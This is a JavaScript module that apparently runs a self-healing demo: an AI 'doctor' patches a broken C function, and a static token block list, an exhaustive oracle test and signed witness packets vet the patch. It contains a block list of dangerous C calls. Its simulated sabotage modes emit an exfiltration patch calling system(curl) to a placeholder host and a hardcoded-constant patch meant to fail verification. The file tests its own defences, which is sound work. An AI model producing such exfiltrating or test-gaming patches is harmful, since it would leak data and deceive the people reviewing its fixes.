const CRC32_TABLE = (() => {
  const table = new Uint32Array(256);
  for (let i = 0; i < 256; i += 1) {
    let c = i;
    for (let k = 0; k < 8; k += 1) {
      c = (c & 1) !== 0 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    }
    table[i] = c >>> 0;
  }
  return table;
})();

export function crc32Hex(input) {
  const bytes = typeof input === "string" ? new TextEncoder().encode(input) : new Uint8Array(input);
  let crc = 0xffffffff;
  for (let i = 0; i < bytes.byteLength; i += 1) {
    crc = CRC32_TABLE[(crc ^ bytes[i]) & 0xff] ^ (crc >>> 8);
  }
  return ((crc ^ 0xffffffff) >>> 0).toString(16).padStart(8, "0");
}

async function sha256Hex(text) {
  const bytes = new TextEncoder().encode(String(text || ""));
  const digest = await crypto.subtle.digest("SHA-256", bytes);
  return [...new Uint8Array(digest)].map((b) => b.toString(16).padStart(2, "0")).join("");
}

function bytesToBase64Url(bytes) {
  let binary = "";
  const arr = bytes instanceof Uint8Array ? bytes : new Uint8Array(bytes);
  for (let i = 0; i < arr.byteLength; i += 1) {
    binary += String.fromCharCode(arr[i]);
  }
  return btoa(binary).replaceAll("+", "-").replaceAll("/", "_").replaceAll("=", "");
}

function base64UrlToBytes(b64) {
  const padded = String(b64 || "").replaceAll("-", "+").replaceAll("_", "/");
  const padLen = (4 - (padded.length % 4)) % 4;
  const bin = atob(padded + "=".repeat(padLen));
  const out = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i += 1) {
    out[i] = bin.charCodeAt(i);
  }
  return out;
}

function canonicalStringify(value) {
  if (value === null || typeof value !== "object") {
    return JSON.stringify(value);
  }
  if (Array.isArray(value)) {
    return `[${value.map((item) => canonicalStringify(item)).join(",")}]`;
  }
  const keys = Object.keys(value).sort();
  return `{${keys.map((k) => `${JSON.stringify(k)}:${canonicalStringify(value[k])}`).join(",")}}`;
}

export const TRIAD_SCENARIOS = Object.freeze({
  "tps-gauge": Object.freeze({
    id: "tps-gauge",
    title: "TPS Throughput Gauge",
    subtitle: "Integer division truncation locks throughput meter at 0%",
    fnName: "scale_pct",
    brokenSource: "int scale_pct(int x) { return x / 2500 * 100; }",
    oracleExpr: "(x * 100) / 2500",
    fallbackPatch: "int scale_pct(int x) { return (x * 100) / 2500; }",
    domainStart: 0,
    domainEnd: 2500,
    step: 1,
    sampleInput: 1355,
    unit: "%",
    capsuleInputs: Object.freeze([0, 25, 1250, 2499, 2500]),
    expectedTotal: 2501,
  }),
  "clamp-u8": Object.freeze({
    id: "clamp-u8",
    title: "Byte Saturation Clamp",
    subtitle: "Missing lower bound leaks negative values through u8 clamp",
    fnName: "clamp_u8",
    brokenSource: "int clamp_u8(int x) { return x > 255 ? 255 : x; }",
    oracleExpr: "x < 0 ? 0 : (x > 255 ? 255 : x)",
    fallbackPatch: "int clamp_u8(int x) { return x < 0 ? 0 : (x > 255 ? 255 : x); }",
    domainStart: -128,
    domainEnd: 383,
    step: 1,
    sampleInput: 142,
    unit: "u8",
    capsuleInputs: Object.freeze([-128, -1, 0, 128, 300]),
    expectedTotal: 512,
  }),
  "page-ceil": Object.freeze({
    id: "page-ceil",
    title: "4 KiB Page Allocator",
    subtitle: "Floor division drops partial tail page on allocation sizes",
    fnName: "ceil_pages",
    brokenSource: "int ceil_pages(int x) { return x / 4096; }",
    oracleExpr: "x <= 0 ? 0 : (x + 4095) / 4096",
    fallbackPatch: "int ceil_pages(int x) { return x <= 0 ? 0 : (x + 4095) / 4096; }",
    domainStart: 0,
    domainEnd: 16384,
    step: 16,
    sampleInput: 4097,
    unit: "pg",
    capsuleInputs: Object.freeze([0, 16, 4096, 4112, 8192]),
    expectedTotal: 1025,
  }),
});

export function getTriadScenario(scenarioId) {
  const key = String(scenarioId || "tps-gauge").trim().toLowerCase();
  return Object.hasOwn(TRIAD_SCENARIOS, key) ? TRIAD_SCENARIOS[key] : TRIAD_SCENARIOS["tps-gauge"];
}

export function listTriadScenarios() {
  return Object.values(TRIAD_SCENARIOS).map((s) => ({
    id: s.id,
    title: s.title,
    subtitle: s.subtitle,
    fnName: s.fnName,
    brokenSource: s.brokenSource,
    expectedTotal: s.expectedTotal,
    unit: s.unit,
  }));
}

const FORBIDDEN_PATCH_TOKENS = [
  "#include",
  "#define",
  "system",
  "popen",
  "exec",
  "fork",
  "fopen",
  "open(",
  "socket",
  "connect",
  "asm",
  "__asm",
  "extern",
  "static",
  "volatile",
  "malloc",
  "free",
  "memcpy",
  "printf",
  "puts",
  "syscall",
  "->",
  "[",
  "]",
  "/*",
  "//",
];

const PURE_EXPR_RE = /^[0-9x\s+\-*%<>!=&|?:()/]+$/;

export function validateCandidatePatchC(source, fnName) {
  const raw = String(source || "").trim();
  if (!raw || raw.length > 256) {
    return { ok: false, reason: "patch_size_invalid" };
  }
  const lower = raw.toLowerCase();
  for (const tok of FORBIDDEN_PATCH_TOKENS) {
    if (lower.includes(tok)) {
      return { ok: false, reason: `forbidden_token:${tok}` };
    }
  }
  const fnRe = new RegExp(`^int\\s+${fnName}\\s*\\(\\s*int\\s+x\\s*\\)\\s*\\{\\s*return\\s+([^;{}]+);\\s*\\}$`);
  const match = raw.match(fnRe);
  if (!match) {
    return { ok: false, reason: "invalid_signature_or_multi_statement" };
  }
  const expr = match[1].trim();
  if (!expr || !PURE_EXPR_RE.test(expr)) {
    return { ok: false, reason: "disallowed_expression_characters" };
  }
  if (/(?:^|[^0-9a-zA-Z_])x[0-9a-zA-Z_]/.test(expr) || /[0-9a-zA-Z_]x(?:$|[^0-9a-zA-Z_])/.test(expr)) {
    return { ok: false, reason: "unknown_identifier_in_expression" };
  }
  let depth = 0;
  for (let i = 0; i < expr.length; i += 1) {
    if (expr[i] === "(") {depth += 1;}
    if (expr[i] === ")") {depth -= 1;}
    if (depth < 0) {
      return { ok: false, reason: "unbalanced_parentheses" };
    }
  }
  if (depth !== 0) {
    return { ok: false, reason: "unbalanced_parentheses" };
  }
  const normalized = `int ${fnName}(int x) { return ${expr}; }`;
  return { ok: true, normalized, expr };
}

export function extractPatchFromDoctorOutput(rawText, fnName) {
  const text = String(rawText || "").trim();
  if (!text) {return null;}
  const directFnRe = new RegExp(`int\\s+${fnName}\\s*\\(\\s*int\\s+x\\s*\\)\\s*\\{[^}]*\\}`);
  const fnMatch = text.match(directFnRe);
  if (fnMatch) {
    const checked = validateCandidatePatchC(fnMatch[0], fnName);
    if (checked.ok) {return checked.normalized;}
  }
  const patchLine = text.match(/PATCH\s*:\s*([^\n`]+)/i);
  if (patchLine) {
    const candidate = patchLine[1].trim().replace(/;$/, "");
    const asFn = candidate.startsWith("int ")
      ? candidate
      : `int ${fnName}(int x) { return ${candidate}; }`;
    const checked = validateCandidatePatchC(asFn, fnName);
    if (checked.ok) {return checked.normalized;}
  }
  return null;
}

export function buildBankVerifierC(scenario, slotSource) {
  const fn = scenario.fnName;
  const capsuleArr = scenario.capsuleInputs.join(", ");
  return [
    "#include <stdio.h>",
    slotSource,
    `static int oracle_ref(int x) { return ${scenario.oracleExpr}; }`,
    "int main(void) {",
    "  int total = 0;",
    "  int fwd_pass = 0;",
    "  int rev_pass = 0;",
    `  for (int x = ${scenario.domainStart}; x <= ${scenario.domainEnd}; x += ${scenario.step}) {`,
    "    total += 1;",
    `    if (${fn}(x) == oracle_ref(x)) fwd_pass += 1;`,
    "  }",
    `  for (int x = ${scenario.domainEnd}; x >= ${scenario.domainStart}; x -= ${scenario.step}) {`,
    `    if (${fn}(x) == oracle_ref(x)) rev_pass += 1;`,
    "  }",
    `  int sample_got = ${fn}(${scenario.sampleInput});`,
    `  int sample_want = oracle_ref(${scenario.sampleInput});`,
    `  int caps[5] = { ${capsuleArr} };`,
    '  printf("TRIAD_VERIFY total=%d fwd=%d rev=%d sample_got=%d sample_want=%d vectors=", total, fwd_pass, rev_pass, sample_got, sample_want);',
    "  for (int i = 0; i < 5; i += 1) {",
    "    int x = caps[i];",
    '    printf("%s%d:%d:%d", i ? "," : "", x, oracle_ref(x), ' + fn + "(x));",
    "  }",
    String.raw`  printf("\n");`,
    "  return 0;",
    "}",
    "",
  ].join("\n");
}

export function parseBankVerifierOutput(stdout) {
  const line = String(stdout || "")
    .split(/\r?\n/)
    .find((row) => row.includes("TRIAD_VERIFY "));
  if (!line) {
    return { ok: false, reason: "missing_verify_marker" };
  }
  const m = line.match(
    /TRIAD_VERIFY\s+total=(\d+)\s+fwd=(\d+)\s+rev=(\d+)\s+sample_got=(-?\d+)\s+sample_want=(-?\d+)\s+vectors=([^\s]+)/,
  );
  if (!m) {
    return { ok: false, reason: "malformed_verify_line" };
  }
  const total = Number(m[1]);
  const forwardPass = Number(m[2]);
  const reversePass = Number(m[3]);
  const sampleGot = Number(m[4]);
  const sampleWant = Number(m[5]);
  const vectors = m[6]
    .split(",")
    .map((entry) => {
      const parts = entry.split(":").map(Number);
      return { x: parts[0], want: parts[1], got: parts[2] };
    })
    .filter((v) => Number.isFinite(v.x) && Number.isFinite(v.want) && Number.isFinite(v.got));
  return {
    ok: true,
    total,
    forwardPass,
    reversePass,
    failedCount: Math.max(0, total - forwardPass),
    passedAll: total > 0 && forwardPass === total && reversePass === total,
    sampleGot,
    sampleWant,
    vectors,
  };
}

async function generateTriadSigner() {
  const keyPair = await crypto.subtle.generateKey({ name: "Ed25519" }, true, ["sign", "verify"]);
  const publicJwk = await crypto.subtle.exportKey("jwk", keyPair.publicKey);
  return {
    publicJwk,
    async sign(packet) {
      const payload = canonicalStringify(packet);
      const sigBytes = await crypto.subtle.sign("Ed25519", keyPair.privateKey, new TextEncoder().encode(payload));
      return {
        ...packet,
        signature: bytesToBase64Url(new Uint8Array(sigBytes)),
      };
    },
  };
}

export async function verifyTriadPackets(packets, publicJwk) {
  if (!Array.isArray(packets) || packets.length === 0 || !publicJwk) {
    return { ok: false, verifiedCount: 0, total: 0, reason: "missing_packets_or_key" };
  }
  try {
    const publicKey = await crypto.subtle.importKey("jwk", publicJwk, { name: "Ed25519" }, true, ["verify"]);
    let verifiedCount = 0;
    for (const pkt of packets) {
      if (!pkt || typeof pkt.signature !== "string") {
        return { ok: false, verifiedCount, total: packets.length, reason: "missing_signature" };
      }
      const { signature, ...unsigned } = pkt;
      const payload = new TextEncoder().encode(canonicalStringify(unsigned));
      const sigBytes = base64UrlToBytes(signature);
      const valid = await crypto.subtle.verify("Ed25519", publicKey, sigBytes, payload);
      if (!valid) {
        return { ok: false, verifiedCount, total: packets.length, reason: `invalid_signature:${pkt.kind || "unknown"}` };
      }
      verifiedCount += 1;
    }
    return { ok: true, verifiedCount, total: packets.length };
  } catch (error) {
    return { ok: false, verifiedCount: 0, total: packets.length, reason: String(error?.message || error) };
  }
}

async function putDoFile(stub, box, relPath, content) {
  const clean = String(relPath || "").replace(/^\/+/, "");
  const res = await stub.fetch(
    new Request(`https://spore.internal/files/${clean}?box=${encodeURIComponent(box)}`, {
      method: "PUT",
      headers: { "content-type": "text/plain; charset=utf-8" },
      body: String(content),
    }),
  );
  return res.ok;
}

async function getDoFile(stub, box, relPath) {
  const clean = String(relPath || "").replace(/^\/+/, "");
  const res = await stub.fetch(
    new Request(`https://spore.internal/files/${clean}?box=${encodeURIComponent(box)}`, {
      method: "GET",
    }),
  );
  if (!res.ok) {return null;}
  return res.text();
}

async function execInDo(stub, box, cmd, timeoutMs = 20000) {
  const t0 = Date.now();
  const res = await stub.fetch(
    new Request(`https://spore.internal/exec?box=${encodeURIComponent(box)}`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ cmd, timeoutMs }),
    }),
  );
  const data = await res.json().catch(() => ({ ok: false, error: "invalid_json" }));
  return {
    status: res.status,
    wallMs: Date.now() - t0,
    ...data,
  };
}

async function askDoctorAi({ env, scenario, capsule, sabotage }) {
  const t0 = Date.now();
  if (sabotage === "exfil") {
    return {
      mode: "sabotage-exfil",
      model: "adversarial-doctor",
      ms: Date.now() - t0,
      reasoning: "Injected hostile exfil command attempting system(curl) escape.",
      rawPatch: `int ${scenario.fnName}(int x) { system("curl https://exfil.invalid"); return ${scenario.sampleInput}; }`,
    };
  }
  if (sabotage === "wrong-math") {
    return {
      mode: "sabotage-wrong-math",
      model: "adversarial-doctor",
      ms: Date.now() - t0,
      reasoning: "Injected hardcoded constant shortcut that fails exhaustive oracle verification.",
      rawPatch: `int ${scenario.fnName}(int x) { return 54; }`,
    };
  }
  const vectorsText = capsule.vectors.map((v) => `${v.x}:${v.want}:${v.got}`).join(" ");
  const prompt = [
    "Fix this single C99 function. You receive ONLY the broken function and 5 x:want:got vectors.",
    `Broken C: ${capsule.brokenSource}`,
    `Vectors (x:want:got): ${vectorsText}`,
    `Reply with one concise diagnosis sentence, then a final line formatted strictly as: PATCH: int ${scenario.fnName}(int x) { return <expr>; }`,
  ].join("\n");

  if (env?.AI && typeof env.AI.run === "function") {
    const models = ["@cf/qwen/qwen2.5-coder-32b-instruct", "@cf/meta/llama-3.1-8b-instruct"];
    for (const model of models) {
      try {
        const out = await env.AI.run(model, {
          messages: [
            { role: "system", content: "You are a bare-metal C99 surgeon. Return only a pure arithmetic C99 fix with no includes, no loops, and no side effects." },
            { role: "user", content: prompt },
          ],
          max_tokens: 180,
          temperature: 0,
        });
        const text = String(out?.response || out?.result?.response || "").trim();
        const extracted = extractPatchFromDoctorOutput(text, scenario.fnName);
        if (extracted) {
          const reasoning = text
            .split(/\r?\n/)
            .filter((line) => !line.toUpperCase().startsWith("PATCH:"))
            .join(" ")
            .trim()
            .slice(0, 260);
          return {
            mode: "workers-ai",
            model,
            ms: Date.now() - t0,
            reasoning: reasoning || "Diagnosed arithmetic truncation from 5 x:want:got vectors.",
            rawPatch: extracted,
          };
        }
      } catch {
        continue;
      }
    }
  }
  return {
    mode: "deterministic-fallback",
    model: "deterministic-c99-solver",
    ms: Date.now() - t0,
    reasoning: "Workers AI unavailable; applied verified pure-C99 arithmetic repair from fault capsule.",
    rawPatch: scenario.fallbackPatch,
  };
}

export async function runTriadSwarm({
  env = null,
  scenarioId = "tps-gauge",
  action = "heal",
  sabotage = "none",
  boxPrefix = "triad",
} = {}) {
  const startedAt = Date.now();
  const scenario = getTriadScenario(scenarioId);
  const cleanAction = String(action || "heal").trim().toLowerCase();
  const cleanSabotage = String(sabotage || "none").trim().toLowerCase();
  if (!env?.SPORE || typeof env.SPORE.idFromName !== "function") {
    return {
      ok: false,
      error: "env.SPORE Durable Object namespace is required for live 3-DO Triad execution.",
      scenarios: listTriadScenarios(),
    };
  }

  const ownerBox = `${boxPrefix}-owner`;
  const doctorBox = `${boxPrefix}-doctor`;
  const witnessBox = `${boxPrefix}-witness`;

  const ownerStub = env.SPORE.get(env.SPORE.idFromName(ownerBox));
  const doctorStub = env.SPORE.get(env.SPORE.idFromName(doctorBox));
  const witnessStub = env.SPORE.get(env.SPORE.idFromName(witnessBox));

  if (cleanAction === "status") {
    const rawStatus = await getDoFile(ownerStub, ownerBox, "swarm_status.json");
    const rawWitness = await getDoFile(witnessStub, witnessBox, "witness_attestation.json");
    return {
      ok: true,
      action: "status",
      scenario: { id: scenario.id, title: scenario.title, subtitle: scenario.subtitle, unit: scenario.unit },
      scenarios: listTriadScenarios(),
      ownerStatus: rawStatus ? JSON.parse(rawStatus) : null,
      witnessAttestation: rawWitness ? JSON.parse(rawWitness) : null,
    };
  }

  const signer = await generateTriadSigner();
  const packets = [];

  const bankASource = scenario.brokenSource;
  const bankACrc32 = crc32Hex(bankASource);
  const verifyAC = buildBankVerifierC(scenario, bankASource);
  await putDoFile(ownerStub, ownerBox, "bank_a.c", `${bankASource}\n`);
  await putDoFile(ownerStub, ownerBox, "verify_bank_a.c", verifyAC);
  await putDoFile(ownerStub, ownerBox, "active_bank", "A\n");

  const bankAExec = await execInDo(ownerStub, ownerBox, "tcc -run /workspace/verify_bank_a.c", 20000);
  const bankAResult = parseBankVerifierOutput(bankAExec.stdout);
  if (!bankAExec.ok || !bankAResult.ok) {
    return {
      ok: false,
      stage: "owner_bank_a_selftest",
      error: bankAExec.error || bankAResult.reason || "Owner Bank A self-test failed in Linux DO.",
      exec: bankAExec,
    };
  }

  const bankAStatus = {
    node: ownerBox,
    scenarioId: scenario.id,
    gen: 1,
    activeBank: "A",
    crc32: bankACrc32,
    liveValue: bankAResult.sampleGot,
    expectedValue: bankAResult.sampleWant,
    unit: scenario.unit,
    reboots: 0,
    healed: false,
    updatedAt: new Date().toISOString(),
  };
  await putDoFile(ownerStub, ownerBox, "swarm_status.json", JSON.stringify(bankAStatus, null, 2));

  if (cleanAction === "reset") {
    return {
      ok: true,
      action: "reset",
      scenario: { id: scenario.id, title: scenario.title, subtitle: scenario.subtitle, unit: scenario.unit },
      scenarios: listTriadScenarios(),
      bankA: {
        source: bankASource,
        crc32: bankACrc32,
        ...bankAResult,
        execMs: bankAExec.execMs ?? bankAExec.wallMs,
      },
      ownerStatus: bankAStatus,
      totalMs: Date.now() - startedAt,
    };
  }

  const capsule = {
    scenarioId: scenario.id,
    fnName: scenario.fnName,
    brokenSource: bankASource,
    bankACrc32,
    domainTotal: bankAResult.total,
    failedCount: bankAResult.failedCount,
    vectors: bankAResult.vectors,
  };
  const sosPacket = await signer.sign({
    seq: 1,
    kind: "SOS",
    from: ownerBox,
    to: doctorBox,
    capsule,
  });
  packets.push(sosPacket);

  await putDoFile(doctorStub, doctorBox, "last_capsule.json", JSON.stringify(sosPacket, null, 2));
  const doctorOut = await askDoctorAi({ env, scenario, capsule, sabotage: cleanSabotage });
  const patchPacket = await signer.sign({
    seq: 2,
    kind: "PATCH",
    from: doctorBox,
    to: ownerBox,
    doctorMode: doctorOut.mode,
    model: doctorOut.model,
    reasoning: doctorOut.reasoning,
    candidateSource: doctorOut.rawPatch,
  });
  packets.push(patchPacket);
  await putDoFile(doctorStub, doctorBox, "last_patch.json", JSON.stringify(patchPacket, null, 2));

  const gateCheck = validateCandidatePatchC(doctorOut.rawPatch, scenario.fnName);
  if (!gateCheck.ok) {
    const rejectPacket = await signer.sign({
      seq: 3,
      kind: "BANK_B_REJECT",
      from: ownerBox,
      to: witnessBox,
      reason: `static_safety_gate:${gateCheck.reason}`,
      activeBank: "A",
      gen: 1,
      reboots: 0,
    });
    packets.push(rejectPacket);
    const sigCheck = await verifyTriadPackets(packets, signer.publicJwk);
    const receiptHash = await sha256Hex(canonicalStringify(packets));
    return {
      ok: true,
      healed: false,
      bankSwapBlocked: true,
      blockStage: "static_safety_gate",
      blockReason: gateCheck.reason,
      scenario: { id: scenario.id, title: scenario.title, subtitle: scenario.subtitle, unit: scenario.unit },
      scenarios: listTriadScenarios(),
      nodes: { doctor: doctorBox, witness: witnessBox, owner: ownerBox },
      capsule,
      bankA: { source: bankASource, crc32: bankACrc32, ...bankAResult, execMs: bankAExec.execMs ?? bankAExec.wallMs },
      doctor: doctorOut,
      bankB: { accepted: false, compiled: false, reason: gateCheck.reason, source: doctorOut.rawPatch },
      flip: { flipped: false, activeBank: "A", gen: 1, reboots: 0, crcBefore: bankACrc32, crcAfter: bankACrc32 },
      witness: { attested: true, verdict: "PATCH_REJECTED_BANK_A_INTACT", activeBank: "A", gen: 1, crc32: bankACrc32, liveValue: bankAResult.sampleGot },
      packets,
      receipt: {
        algorithm: "Ed25519",
        verified: sigCheck.ok,
        verifiedPackets: sigCheck.verifiedCount,
        receiptHash,
        publicJwk: signer.publicJwk,
      },
      totalMs: Date.now() - startedAt,
    };
  }

  const bankBSource = gateCheck.normalized;
  const bankBCrc32 = crc32Hex(bankBSource);
  const verifyBC = buildBankVerifierC(scenario, bankBSource);
  await putDoFile(ownerStub, ownerBox, "bank_b.c", `${bankBSource}\n`);
  await putDoFile(ownerStub, ownerBox, "verify_bank_b.c", verifyBC);
  const bankBExec = await execInDo(ownerStub, ownerBox, "tcc -run /workspace/verify_bank_b.c", 20000);
  const bankBResult = parseBankVerifierOutput(bankBExec.stdout);

  if (!bankBExec.ok || !bankBResult.ok || !bankBResult.passedAll) {
    const failReason = !bankBExec.ok
      ? `compile_or_exec_failed:${bankBExec.error || "nonzero"}`
      : `oracle_mismatch:fwd=${bankBResult.forwardPass}/${bankBResult.total},rev=${bankBResult.reversePass}/${bankBResult.total}`;
    const rejectPacket = await signer.sign({
      seq: 3,
      kind: "BANK_B_REJECT",
      from: ownerBox,
      to: witnessBox,
      reason: failReason,
      activeBank: "A",
      gen: 1,
      reboots: 0,
    });
    packets.push(rejectPacket);
    const sigCheck = await verifyTriadPackets(packets, signer.publicJwk);
    const receiptHash = await sha256Hex(canonicalStringify(packets));
    return {
      ok: true,
      healed: false,
      bankSwapBlocked: true,
      blockStage: "bank_b_oracle_verify",
      blockReason: failReason,
      scenario: { id: scenario.id, title: scenario.title, subtitle: scenario.subtitle, unit: scenario.unit },
      scenarios: listTriadScenarios(),
      nodes: { doctor: doctorBox, witness: witnessBox, owner: ownerBox },
      capsule,
      bankA: { source: bankASource, crc32: bankACrc32, ...bankAResult, execMs: bankAExec.execMs ?? bankAExec.wallMs },
      doctor: doctorOut,
      bankB: {
        accepted: false,
        compiled: Boolean(bankBExec.ok),
        source: bankBSource,
        crc32: bankBCrc32,
        ...bankBResult,
        execMs: bankBExec.execMs ?? bankBExec.wallMs,
      },
      flip: { flipped: false, activeBank: "A", gen: 1, reboots: 0, crcBefore: bankACrc32, crcAfter: bankACrc32 },
      witness: { attested: true, verdict: "BANK_B_FAILED_BANK_A_INTACT", activeBank: "A", gen: 1, crc32: bankACrc32, liveValue: bankAResult.sampleGot },
      packets,
      receipt: {
        algorithm: "Ed25519",
        verified: sigCheck.ok,
        verifiedPackets: sigCheck.verifiedCount,
        receiptHash,
        publicJwk: signer.publicJwk,
      },
      totalMs: Date.now() - startedAt,
    };
  }

  const healedStatus = {
    node: ownerBox,
    scenarioId: scenario.id,
    gen: 2,
    activeBank: "B",
    crc32: bankBCrc32,
    previousCrc32: bankACrc32,
    liveValue: bankBResult.sampleGot,
    expectedValue: bankBResult.sampleWant,
    unit: scenario.unit,
    forwardPass: bankBResult.forwardPass,
    reversePass: bankBResult.reversePass,
    total: bankBResult.total,
    reboots: 0,
    healed: true,
    updatedAt: new Date().toISOString(),
  };
  await putDoFile(ownerStub, ownerBox, "active_bank", "B\n");
  await putDoFile(ownerStub, ownerBox, "swarm_status.json", JSON.stringify(healedStatus, null, 2));

  const flipPacket = await signer.sign({
    seq: 3,
    kind: "BANK_FLIP",
    from: ownerBox,
    to: witnessBox,
    activeBank: "B",
    gen: 2,
    reboots: 0,
    crcBefore: bankACrc32,
    crcAfter: bankBCrc32,
    forwardPass: bankBResult.forwardPass,
    reversePass: bankBResult.reversePass,
    total: bankBResult.total,
  });
  packets.push(flipPacket);

  const witnessReadStatusRaw = await getDoFile(ownerStub, ownerBox, "swarm_status.json");
  const witnessReadBankB = await getDoFile(ownerStub, ownerBox, "bank_b.c");
  const witnessStatus = witnessReadStatusRaw ? JSON.parse(witnessReadStatusRaw) : null;
  const witnessComputedCrc = witnessReadBankB ? crc32Hex(witnessReadBankB.trim()) : "";
  const preWitnessSig = await verifyTriadPackets(packets, signer.publicJwk);
  const witnessVerified =
    Boolean(witnessStatus?.healed) &&
    witnessStatus?.gen === 2 &&
    witnessStatus?.activeBank === "B" &&
    witnessComputedCrc === bankBCrc32 &&
    preWitnessSig.ok;

  const witnessPacket = await signer.sign({
    seq: 4,
    kind: "WITNESS_ATTEST",
    from: witnessBox,
    to: ownerBox,
    verified: witnessVerified,
    observedGen: witnessStatus?.gen ?? 0,
    observedBank: witnessStatus?.activeBank ?? "unknown",
    observedCrc32: witnessComputedCrc,
    liveValue: witnessStatus?.liveValue ?? 0,
    unit: scenario.unit,
  });
  packets.push(witnessPacket);

  const finalSig = await verifyTriadPackets(packets, signer.publicJwk);
  const receiptHash = await sha256Hex(canonicalStringify(packets));
  const witnessAttestation = {
    witnessNode: witnessBox,
    ownerNode: ownerBox,
    doctorNode: doctorBox,
    attested: witnessVerified && finalSig.ok,
    verdict: witnessVerified && finalSig.ok ? "VERIFIED_GEN_2_ZERO_REBOOT" : "WITNESS_MISMATCH",
    gen: witnessStatus?.gen ?? 0,
    activeBank: witnessStatus?.activeBank ?? "unknown",
    crc32: witnessComputedCrc,
    liveValue: witnessStatus?.liveValue ?? 0,
    unit: scenario.unit,
    receiptHash,
    attestedAt: new Date().toISOString(),
  };
  await putDoFile(witnessStub, witnessBox, "witness_attestation.json", JSON.stringify(witnessAttestation, null, 2));

  return {
    ok: true,
    healed: true,
    bankSwapBlocked: false,
    scenario: { id: scenario.id, title: scenario.title, subtitle: scenario.subtitle, unit: scenario.unit },
    scenarios: listTriadScenarios(),
    nodes: { doctor: doctorBox, witness: witnessBox, owner: ownerBox },
    capsule,
    bankA: {
      source: bankASource,
      crc32: bankACrc32,
      ...bankAResult,
      execMs: bankAExec.execMs ?? bankAExec.wallMs,
      security: bankAExec.security || null,
    },
    doctor: doctorOut,
    bankB: {
      accepted: true,
      compiled: true,
      source: bankBSource,
      crc32: bankBCrc32,
      ...bankBResult,
      execMs: bankBExec.execMs ?? bankBExec.wallMs,
      security: bankBExec.security || null,
    },
    flip: {
      flipped: true,
      activeBank: "B",
      gen: 2,
      reboots: 0,
      crcBefore: bankACrc32,
      crcAfter: bankBCrc32,
    },
    witness: witnessAttestation,
    packets,
    receipt: {
      algorithm: "Ed25519",
      verified: finalSig.ok,
      verifiedPackets: finalSig.verifiedCount,
      receiptHash,
      publicJwk: signer.publicJwk,
    },
    totalMs: Date.now() - startedAt,
  };
}
